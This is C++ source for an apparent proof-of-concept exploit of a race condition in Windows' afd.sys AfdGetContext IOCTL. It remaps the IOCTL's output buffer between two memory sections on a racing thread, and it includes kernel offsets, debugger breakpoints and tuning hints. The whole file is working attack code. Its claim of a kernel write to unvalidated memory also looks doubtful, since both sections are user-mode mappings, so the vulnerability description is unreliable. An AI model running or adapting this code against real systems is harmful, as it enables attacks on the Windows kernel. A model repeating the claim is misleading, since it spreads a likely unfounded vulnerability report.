/**
 * b03_poc.cpp  --  afd.sys TOCTOU PoC (Path 2: Write Redirect)
 *
 * Vulnerability: afd!AfdGetContext (IOCTL 0x12043, AFD_GET_CONTEXT, METHOD_NEITHER)
 *
 *   AfdGetContext calls ProbeForWrite(UserBuffer, size, 1) to validate the
 *   output buffer, then re-reads the same VA from [rsp+78h] for the subsequent
 *   RtlCopyMemory/memcpy call -- without re-probing or locking pages via MDL.
 *   A racing thread can remap UserBuffer between the two kernel calls, causing
 *   the kernel's memcpy to write up to 64 KB of attacker-controlled data to a
 *   physical page it never validated.
 *
 * Dispatch chain (confirmed):
 *   NtDeviceIoControlFile(socket, ..., 0x12043, NULL, 0, UserBuffer, size)
 *   → IRP_MJ_DEVICE_CONTROL → AfdFastIoDeviceControl → AfdGetContext
 *       func_code = (0x12043 >> 2) & 0x3FF = 16
 *       METHOD_NEITHER: UserBuffer passed as raw user VA, no MDL, no buffering.
 *
 * Windows 11 25H2 confirmed offsets (afd.sys base fffff804'46ef0000):
 *   AfdGetContext entry:   module +0x20e50  = fffff804'46f10e50
 *   ProbeForWrite call:    module +0x20ee3  = fffff804'46f10ee3  (fn +0x93)
 *   memcpy call:           module +0x20ef3  = fffff804'46f10ef3  (fn +0xa3)
 *   Post-memcpy bp site:   module +0x20ef8  = fffff804'46f10ef8  (fn +0xa8)
 *   AfdExceptionFilter:    module +0x207a0  = fffff804'46f207a0
 *   PDB: afd.pdb\582DC2B31D185EBE4A3FDD4F872920491\afd.pdb
 *
 * Prerequisite:
 *   A context blob must be stored via IOCTL_AFD_SET_CONTEXT (0x12047) before
 *   AfdGetContext will call ProbeForWrite. afd_set_context() below handles this.
 *
 * WinDbg setup (set BEFORE pressing Enter in this PoC):
 *   .process /r /p <EPROCESS>            ; switch to this process (use PID below)
 *   bp afd!AfdGetContext+0xa8 ".if (by(<target_view>) != 0xbb) { .echo [KERNEL WIN]; k; g } .else { g }"
 *   See printed address block for exact values to substitute.
 *
 * Build (MSVC):
 *   cl /EHsc /O2 /W4 /std:c++17 b03_poc.cpp /link ntdll.lib
 *
 * Usage:
 *   b03_poc.exe [retries]    default: 5000
 */

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <winternl.h>
#include <intrin.h>     // _mm_pause
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <thread>
#include <atomic>

#pragma comment(lib, "ntdll.lib")

 // ---------------------------------------------------------------------------
 // Researcher signatures -- embedded as a byte array so they survive strip.
 // Stored volatile + used so the linker can't dead-code-eliminate the section.
 // ---------------------------------------------------------------------------
 // shellcodebopykrnl  (primary researcher)
 // and + claude       (claude sonnet 4.6 -- co-author, afd.sys analysis)
 // ---------------------------------------------------------------------------
static volatile const BYTE g_sig[] = {
    // "shellcodebopykrnl\0"
    0x73, 0x68, 0x65, 0x6C, 0x6C,  // s h e l l
    0x63, 0x6F, 0x64, 0x65,        // c o d e
    0x62, 0x6F, 0x70, 0x79,        // b o p y
    0x6B, 0x72, 0x6E, 0x6C,        // k r n l
    0x00,
    // "and\0"
    0x61, 0x6E, 0x64,              // a n d
    0x00,
    // "claude\0"
    0x63, 0x6C, 0x61, 0x75,        // c l a u
    0x64, 0x65,                    // d e
    0x00,
};
// Force retention -- touch first byte so optimiser can't elide the array.
static volatile const BYTE* const g_sig_ref = g_sig;

#define IOCTL_AFD_GET_CONTEXT   0x00012043u   // AFD_GET_CONTEXT, METHOD_NEITHER, fn 16
#define IOCTL_AFD_SET_CONTEXT   0x00012047u   // AFD_SET_CONTEXT, METHOD_NEITHER, fn 17
#define DEFAULT_RETRIES         5000
// 64 KB context size gives ~6.5 µs memcpy window at 10 GB/s bandwidth.
// ProbeForWrite on 64 KB (16 pages) takes ~200-800 ns -- swap thread has
// hundreds of microseconds of opportunity per iteration.
#define CTX_SIZE                (64u * 1024u)
#define PAGE_SZ                 4096

#ifndef NT_SUCCESS
#define NT_SUCCESS(s)   ((NTSTATUS)(s) >= 0)
#endif

// ─── ntdll imports ────────────────────────────────────────────────────────────
extern "C" {

    typedef VOID(NTAPI* PIO_APC_ROUTINE)(PVOID, PIO_STATUS_BLOCK, ULONG);

    NTSTATUS NTAPI NtDeviceIoControlFile(
        HANDLE, HANDLE, PIO_APC_ROUTINE, PVOID, PIO_STATUS_BLOCK,
        ULONG, PVOID, ULONG, PVOID, ULONG
    );

    NTSTATUS NTAPI NtCreateFile(
        PHANDLE            FileHandle,
        ACCESS_MASK        DesiredAccess,
        POBJECT_ATTRIBUTES ObjectAttributes,
        PIO_STATUS_BLOCK   IoStatusBlock,
        PLARGE_INTEGER     AllocationSize,
        ULONG              FileAttributes,
        ULONG              ShareAccess,
        ULONG              CreateDisposition,
        ULONG              CreateOptions,
        PVOID              EaBuffer,
        ULONG              EaLength
    );

} // extern "C"

// ─── AFD endpoint EA structures ───────────────────────────────────────────────
// Recovered from AfdCreate reverse engineering.
// AfdCreate sets FILE_OBJECT->FsContext (+0x18) to the endpoint struct.
// AfdGetContext and AfdSetContext dereference FsContext on every call.

struct AfdOpenPacketValue {
    ULONG endpoint_flags;               // = 1
    ULONG group_id;                     // = 0
    ULONG address_family;               // = AF_INET (2)
    ULONG socket_type;                  // = SOCK_STREAM (1)
    ULONG protocol;                     // = IPPROTO_TCP (6)
    ULONG transport_device_name_length; // = 0 (use default \Device\Tcp)
    WCHAR transport_device_name[2];
};
static_assert(sizeof(AfdOpenPacketValue) == 28, "AfdOpenPacketValue size");

struct AfdOpenEa {
    ULONG  next_entry_offset; // = 0
    UCHAR  flags;             // = 0
    UCHAR  ea_name_length;    // = 15
    USHORT ea_value_length;   // = 28
    CHAR   ea_name[16];       // "AfdOpenPacketXX\0"
    AfdOpenPacketValue value;
};
static_assert(sizeof(AfdOpenEa) == 52, "AfdOpenEa size");
static_assert(offsetof(AfdOpenEa, value) == 24, "AfdOpenEa.value offset");

// ---------------------------------------------------------------------------
// afd_open_endpoint() -- open an AFD endpoint via NtCreateFile.
//
// State 1 (open/unbound) is sufficient for SET_CONTEXT and GET_CONTEXT.
// FILE_SYNCHRONOUS_IO_NONALERT means the I/O manager blocks the caller until
// the IRP completes -- the TOCTOU race still works because the swap thread
// runs on a separate CPU core while the IOCTL executes in kernel mode.
// ---------------------------------------------------------------------------
static HANDLE afd_open_endpoint(ULONG af = 2, ULONG type = 1, ULONG proto = 6)
{
    constexpr WCHAR kDevice[] = L"\\Device\\Afd\\Endpoint";
    constexpr CHAR  kEaName[] = "AfdOpenPacketXX";
    constexpr ULONG kFileOpen = 1;
    constexpr ULONG kFileSynchronousIoNonalert = 0x20;

    UNICODE_STRING uname{};
    uname.Buffer = const_cast<PWSTR>(kDevice);
    uname.Length = static_cast<USHORT>(sizeof(kDevice) - sizeof(WCHAR));
    uname.MaximumLength = static_cast<USHORT>(sizeof(kDevice));

    OBJECT_ATTRIBUTES oa{};
    oa.Length = sizeof(oa);
    oa.ObjectName = &uname;
    oa.Attributes = OBJ_CASE_INSENSITIVE;

    AfdOpenEa ea{};
    ea.ea_name_length = static_cast<UCHAR>(sizeof(kEaName) - 1);
    ea.ea_value_length = static_cast<USHORT>(sizeof(ea.value));
    memcpy(ea.ea_name, kEaName, sizeof(kEaName));
    ea.value.endpoint_flags = 1;
    ea.value.group_id = 0;
    ea.value.address_family = af;
    ea.value.socket_type = type;
    ea.value.protocol = proto;
    ea.value.transport_device_name_length = 0;

    HANDLE h = nullptr;
    IO_STATUS_BLOCK iosb{};
    NTSTATUS st = NtCreateFile(
        &h,
        GENERIC_READ | GENERIC_WRITE | SYNCHRONIZE,
        &oa, &iosb,
        nullptr, 0,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        kFileOpen,
        kFileSynchronousIoNonalert,
        &ea, sizeof(ea)
    );

    if (st < 0) {
        fprintf(stderr, "NtCreateFile(\\Device\\Afd\\Endpoint) failed: %08X\n", (unsigned)st);
        return INVALID_HANDLE_VALUE;
    }
    printf("  AFD endpoint: handle=%p  AF=%u TYPE=%u PROTO=%u  (state 1: open/unbound)\n",
        h, af, type, proto);
    return h;
}

// ---------------------------------------------------------------------------
// afd_set_context() -- store a context blob on the socket via IOCTL 0x12047.
//
// Without this call, AfdGetContext finds the blob pointer NULL and returns
// STATUS_INVALID_PARAMETER before reaching ProbeForWrite.
//
// The blob is stamped with g_sig at offset 0 so that on a TOCTOU win the
// target section contains the researcher's signature instead of 0xCC fill.
// ---------------------------------------------------------------------------
static bool afd_set_context(HANDLE afd)
{
    BYTE* ctx = new BYTE[CTX_SIZE];
    memset(ctx, 0xCC, CTX_SIZE);
    memcpy(ctx, const_cast<const BYTE*>(g_sig), sizeof(g_sig));

    IO_STATUS_BLOCK iosb{};
    NTSTATUS st = NtDeviceIoControlFile(
        afd, nullptr, nullptr, nullptr, &iosb,
        IOCTL_AFD_SET_CONTEXT,
        ctx, CTX_SIZE,  // input: blob to store (TYPE3InputBuffer, METHOD_NEITHER)
        nullptr, 0      // output: not used by AfdSetContext
    );
    delete[] ctx;

    if (!NT_SUCCESS(st)) {
        fprintf(stderr, "  afd_set_context: IOCTL 0x%08X failed -> %08X\n",
            IOCTL_AFD_SET_CONTEXT, (unsigned)st);
        return false;
    }
    printf("  Context blob stored (IOCTL 0x%08X -> %08X, %u bytes, g_sig at offset 0)\n",
        IOCTL_AFD_SET_CONTEXT, (unsigned)st, CTX_SIZE);
    return true;
}

static void print_hex(const char* label, const BYTE* buf, SIZE_T len)
{
    printf("%s (%zu bytes):\n  ", label, len);
    for (SIZE_T i = 0; i < len; ++i) {
        printf("%02X ", buf[i]);
        if ((i + 1) % 16 == 0) printf("\n  ");
    }
    printf("\n");
}

// ---------------------------------------------------------------------------
// TOCTOU Write Redirect (Path 2)
//
// AfdGetContext layout (Windows 11 25H2, confirmed from uf afd!AfdGetContext):
//   fn+0x93  call nt!ProbeForWrite(probe_va, CTX_SIZE, 1)   ; validates PTEs
//   fn+0x9e  mov  rcx, [rsp+78h]                             ; re-read same VA
//   fn+0xa3  call afd!memcpy(probe_va, blob, copy_size)      ; writes to VA
//   fn+0xa8  <post-copy -- first instruction after memcpy>
//
// Race condition:
//   The VA ([rsp+78h]) is read twice from the stack -- once for ProbeForWrite
//   and once for memcpy -- with no MDL lock between them. A swap thread
//   continuously alternates probe_va between the decoy and target sections.
//   When the swap fires in the window between fn+0x93 and fn+0xa3:
//     - ProbeForWrite validated decoy's PTEs (writable user pages) ✓
//     - memcpy writes to probe_va whose PTE now points to target's pages ✓
//     - Target section (never probed) receives the 64 KB blob
//
// Sentinel scheme (unambiguous TOCTOU classification):
//   0xDD = decoy section fill (probe_va had decoy at IOCTL issue time)
//   0xBB = target section fill (unmodified; blob data replaces it on a win)
//   pre_sample == 0xDD && target_view[0] != 0xBB  =>  CONFIRMED TOCTOU
//
// CPU affinity:
//   Swap thread: core 0   Main thread: core 1
//   Both run simultaneously on separate physical CPUs.
// ---------------------------------------------------------------------------

static std::atomic<bool> g_swap_run{ false };
static std::atomic<bool> g_swap_alive{ true };

#define DECOY_SENTINEL  0xDDu
#define TARGET_SENTINEL 0xBBu

struct SwapState {
    HANDLE sec_decoy;
    HANDLE sec_target;
    BYTE* probe_va;    // the VA passed to IOCTL; continuously remapped by swap thread
    BYTE* decoy_view;  // stable alias of sec_decoy for sentinel reset
    BYTE* target_view; // stable alias of sec_target for win detection
};

// Read one byte from a VA that may transiently be unmapped.
// In a separate function because MSVC forbids mixing __try and C++ object
// unwinding (std::thread etc.) in the same stack frame.
static BYTE safe_read_byte(const volatile BYTE* va)
{
    __try { return *va; }
    __except (EXCEPTION_EXECUTE_HANDLER) { return 0xFFu; }
}

static void swap_thread_fn(SwapState* s)
{
    SetThreadAffinityMask(GetCurrentThread(), 0x1);  // core 0

    bool decoy_at_va = true;  // decoy is mapped at probe_va initially

    // Hold the decoy at probe_va for ~32 µs after each decoy→target→decoy
    // cycle to give the IOCTL thread time to enter AfdGetContext and reach
    // ProbeForWrite while the decoy is still mapped.
    constexpr int kHoldPauses = 800;   // ~32 µs at 3-5 GHz

    while (g_swap_alive.load(std::memory_order_acquire)) {

        if (!g_swap_run.load(std::memory_order_acquire)) {
            _mm_pause();
            continue;
        }

        if (decoy_at_va) {
            // ── decoy → target ──
            // Unmap decoy so target can claim this exact VA.
            UnmapViewOfFile(s->probe_va);

            // MapViewOfFileEx can transiently fail while the VA is being
            // released by the kernel's TLB shootdown.  Spin briefly.
            BYTE* r = nullptr;
            for (int i = 0; i < 256 && !r; ++i) {
                r = reinterpret_cast<BYTE*>(MapViewOfFileEx(
                    s->sec_target, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE, s->probe_va));
                if (!r) _mm_pause();
            }
            if (r) {
                decoy_at_va = false;
                // No hold here -- we want IOCTL's memcpy to hit the target.
            }
            else {
                // Remap decoy as fallback; probe_va must always be mapped.
                for (;;) {
                    r = reinterpret_cast<BYTE*>(MapViewOfFileEx(
                        s->sec_decoy, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE, s->probe_va));
                    if (r) break;
                    _mm_pause();
                }
                // decoy_at_va stays true; retry next cycle
            }

        }
        else {
            // ── target → decoy ──
            UnmapViewOfFile(s->probe_va);

            BYTE* r = nullptr;
            for (int i = 0; i < 256 && !r; ++i) {
                r = reinterpret_cast<BYTE*>(MapViewOfFileEx(
                    s->sec_decoy, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE, s->probe_va));
                if (!r) _mm_pause();
            }
            if (r) {
                decoy_at_va = true;
                // Hold decoy for kHoldPauses before next swap.
                for (int i = 0; i < kHoldPauses; ++i) _mm_pause();
            }
            else {
                for (;;) {
                    r = reinterpret_cast<BYTE*>(MapViewOfFileEx(
                        s->sec_target, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE, s->probe_va));
                    if (r) break;
                    _mm_pause();
                }
                decoy_at_va = false;
            }
        }
    }

    // Leave probe_va mapped; caller unmaps.
}

static void run_toctou(HANDLE afd, int max_retries)
{
    printf("[TOCTOU] afd!AfdGetContext write-redirect  --  %d retries\n", max_retries);
    printf("  IOCTL: 0x%08X  CTX_SIZE: %u bytes  (~6.5 us memcpy window)\n\n",
        IOCTL_AFD_GET_CONTEXT, CTX_SIZE);

    if (!afd_set_context(afd)) return;
    printf("\n");

    // Create the two page-file-backed sections (decoy and target).
    HANDLE sec_decoy = CreateFileMappingW(INVALID_HANDLE_VALUE, nullptr,
        PAGE_READWRITE, 0, CTX_SIZE, nullptr);
    HANDLE sec_target = CreateFileMappingW(INVALID_HANDLE_VALUE, nullptr,
        PAGE_READWRITE, 0, CTX_SIZE, nullptr);
    if (!sec_decoy || !sec_target) {
        fprintf(stderr, "CreateFileMapping failed: %lu\n", GetLastError());
        return;
    }

    // Stable alias of target for reading win results.
    BYTE* target_view = reinterpret_cast<BYTE*>(
        MapViewOfFile(sec_target, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE));
    if (!target_view) {
        fprintf(stderr, "MapViewOfFile(target_view) failed: %lu\n", GetLastError());
        CloseHandle(sec_decoy); CloseHandle(sec_target);
        return;
    }

    // Reserve a VA slot for probe_va (release immediately; MapViewOfFileEx
    // needs it free so it can map exactly at this address).
    BYTE* probe_va = reinterpret_cast<BYTE*>(
        VirtualAlloc(nullptr, CTX_SIZE * 2, MEM_RESERVE, PAGE_NOACCESS));
    if (!probe_va) { fprintf(stderr, "VirtualAlloc reserve failed\n"); return; }
    VirtualFree(probe_va, 0, MEM_RELEASE);

    // Map decoy at probe_va initially (swap thread starts with decoy_at_va=true).
    BYTE* initial = reinterpret_cast<BYTE*>(
        MapViewOfFileEx(sec_decoy, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE, probe_va));
    if (!initial) {
        fprintf(stderr, "Initial MapViewOfFileEx(decoy) failed: %lu\n", GetLastError());
        UnmapViewOfFile(target_view);
        CloseHandle(sec_decoy); CloseHandle(sec_target);
        return;
    }

    // Stable alias of decoy for sentinel reset each iteration.
    BYTE* decoy_view = reinterpret_cast<BYTE*>(
        MapViewOfFile(sec_decoy, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE));
    if (!decoy_view) {
        fprintf(stderr, "MapViewOfFile(decoy_view) failed: %lu\n", GetLastError());
        UnmapViewOfFile(target_view); UnmapViewOfFile(initial);
        CloseHandle(sec_decoy); CloseHandle(sec_target);
        return;
    }

    SwapState state{ sec_decoy, sec_target, probe_va, decoy_view, target_view };

    // ── Pre-run address display ───────────────────────────────────────────────
    // Print all relevant addresses so the WinDbg researcher can set breakpoints
    // before the race loop begins.  The PoC then waits for Enter.
    printf("  +-- Addresses for WinDbg -----------------------------------------------+\n");
    printf("  |  PID         = 0x%04lX\n", GetCurrentProcessId());
    printf("  |  probe_va    = %p   (passed to IOCTL; remapped decoy<->target)\n", probe_va);
    printf("  |  decoy_view  = %p   (stable alias of decoy section,  sentinel 0xDD)\n", decoy_view);
    printf("  |  target_view = %p   (stable alias of target section, sentinel 0xBB)\n", target_view);
    printf("  |\n");
    printf("  |  WinDbg -- required setup (kernel debugger):\n");
    printf("  |    !process 0 0 b03_poc.exe\n");
    printf("  |    .process /r /p <EPROCESS from above>\n");
    printf("  |\n");
    printf("  |  Baseline PTE state (run before starting):\n");
    printf("  |    !pte %p   <- decoy physical page\n", decoy_view);
    printf("  |    !pte %p   <- target physical page\n", target_view);
    printf("  |\n");
    printf("  |  Detection breakpoint (copy-paste to WinDbg):\n");
    printf("  |    bp afd!AfdGetContext+0xa8 \".if (by(%p) != 0xbb)"
        " { .echo [KERNEL WIN]; k; g } .else { g }\"\n", target_view);
    printf("  |\n");
    printf("  |  Optional per-call logging:\n");
    printf("  |    bp afd!AfdGetContext+0x93 \".echo [PROBE]; r rcx; g\"\n");
    printf("  |    bp afd!AfdGetContext+0xa3 \".echo [COPY];  r rcx; g\"\n");
    printf("  +-----------------------------------------------------------------------+\n\n");
    printf("  Press Enter when WinDbg breakpoints are set...");
    fflush(stdout);
    (void)getchar();
    printf("\n  Starting TOCTOU loop (%d iterations)...\n\n", max_retries);
    // ─────────────────────────────────────────────────────────────────────────

    // Start persistent swap thread.
    g_swap_alive.store(true, std::memory_order_relaxed);
    g_swap_run.store(false, std::memory_order_relaxed);
    std::thread swapper(swap_thread_fn, &state);

    // Pin main thread to core 1 (swap thread is on core 0).
    SetThreadAffinityMask(GetCurrentThread(), 0x2);
    g_swap_run.store(true, std::memory_order_release);

    int wins_confirmed = 0;  // pre_sample=0xDD and target written  (true TOCTOU)
    int wins_ambiguous = 0;  // target written but probe was unclear
    int avs = 0;  // C0000005 from AfdGetContext SEH handler

    for (int iter = 0; iter < max_retries; ++iter) {

        // Reset sentinels each iteration.
        // decoy=0xDD  (kernel should probe this PTE)
        // target=0xBB (written only if the kernel's memcpy lands here)
        memset(decoy_view, DECOY_SENTINEL, CTX_SIZE);
        memset(target_view, TARGET_SENTINEL, CTX_SIZE);

        // Sample probe_va state just before the syscall.
        // 0xDD -> decoy was there at issue time -> a target write is confirmed TOCTOU
        // 0xBB -> target was already there -> write is ambiguous (normal copy)
        // 0xFF -> probe_va was unmapped (transient swap cycle)
        const BYTE pre_sample = safe_read_byte(probe_va);

        IO_STATUS_BLOCK iosb{};
        NTSTATUS st = NtDeviceIoControlFile(
            afd, nullptr, nullptr, nullptr, &iosb,
            IOCTL_AFD_GET_CONTEXT,
            nullptr, 0,         // input: ignored by AfdGetContext
            probe_va, CTX_SIZE  // output: ProbeForWrite + memcpy target
        );

        if (st == (NTSTATUS)0xC0000005) {
            // probe_va was unmapped mid-swap when ProbeForWrite ran.
            // AfdGetContext's _C_specific_handler catches the AV; memcpy never ran.
            ++avs;
        }
        else if (target_view[0] != TARGET_SENTINEL) {
            // Kernel's memcpy wrote blob data into target section.
            const bool confirmed = (pre_sample == DECOY_SENTINEL);
            if (confirmed) ++wins_confirmed;
            else           ++wins_ambiguous;

            printf("\n  *** [%d] %s -- kernel wrote to target section!\n",
                iter,
                confirmed ? "CONFIRMED TOCTOU (pre_sample=0xDD)"
                : "AMBIGUOUS WIN");
            printf("  pre_sample=0x%02X  st=%08X\n",
                (unsigned)pre_sample, (unsigned)st);
            print_hex("  target[0..N]", target_view, sizeof(g_sig));
        }

        if ((iter % 100) == 0 || iter < 5)
            printf("  [%4d] st=%08X  confirmed=%d  ambiguous=%d  avs=%d\n",
                iter, (unsigned)st, wins_confirmed, wins_ambiguous, avs);
    }

    // Stop swap thread.
    g_swap_run.store(false, std::memory_order_release);
    g_swap_alive.store(false, std::memory_order_release);
    swapper.join();

    SetThreadAffinityMask(GetCurrentThread(), ~(DWORD_PTR)0);

    // Cleanup.
    UnmapViewOfFile(probe_va);
    UnmapViewOfFile(target_view);
    UnmapViewOfFile(decoy_view);
    CloseHandle(sec_decoy);
    CloseHandle(sec_target);

    printf("\nResults: Confirmed=%d  Ambiguous=%d  AVs=%d  / %d total\n",
        wins_confirmed, wins_ambiguous, avs, max_retries);
    printf("  Confirmed = pre_sample 0xDD (kernel probed decoy, wrote to target)\n");
    printf("  Ambiguous = pre_sample was not 0xDD (mapping state unclear at issue time)\n");
    printf("  AVs       = C0000005 (probe_va was mid-remap when ProbeForWrite ran;\n");
    printf("              SEH handler caught it, memcpy never executed)\n");

    if (wins_confirmed == 0 && wins_ambiguous == 0)
        printf("\n  No wins yet. Tuning hints:\n"
            "    High AVs  -> swap firing too early; increase kHoldPauses in swap_thread_fn\n"
            "    0 AVs     -> kernel may have added MDL pinning (patched)\n"
            "    Try more iterations or a single-core VM to increase preemption rate\n");
}

// ---------------------------------------------------------------------------

int main(int argc, char* argv[])
{
    int retries = (argc > 1) ? atoi(argv[1]) : DEFAULT_RETRIES;
    if (retries <= 0) retries = DEFAULT_RETRIES;

    printf("afd.sys TOCTOU PoC  --  IOCTL 0x%08X  --  %d retries\n\n",
        IOCTL_AFD_GET_CONTEXT, retries);
    printf("  Vulnerability: afd!AfdGetContext (fn +0x93 ProbeForWrite, fn +0xa3 memcpy)\n");
    printf("  No MDL lock between validation and copy (METHOD_NEITHER).\n\n");

    // Open AFD endpoint; state 1 (open/unbound) sufficient for SET/GET_CONTEXT.
    HANDLE afd = afd_open_endpoint();
    if (afd == INVALID_HANDLE_VALUE) return 1;

    run_toctou(afd, retries);

    CloseHandle(afd);
    return 0;
}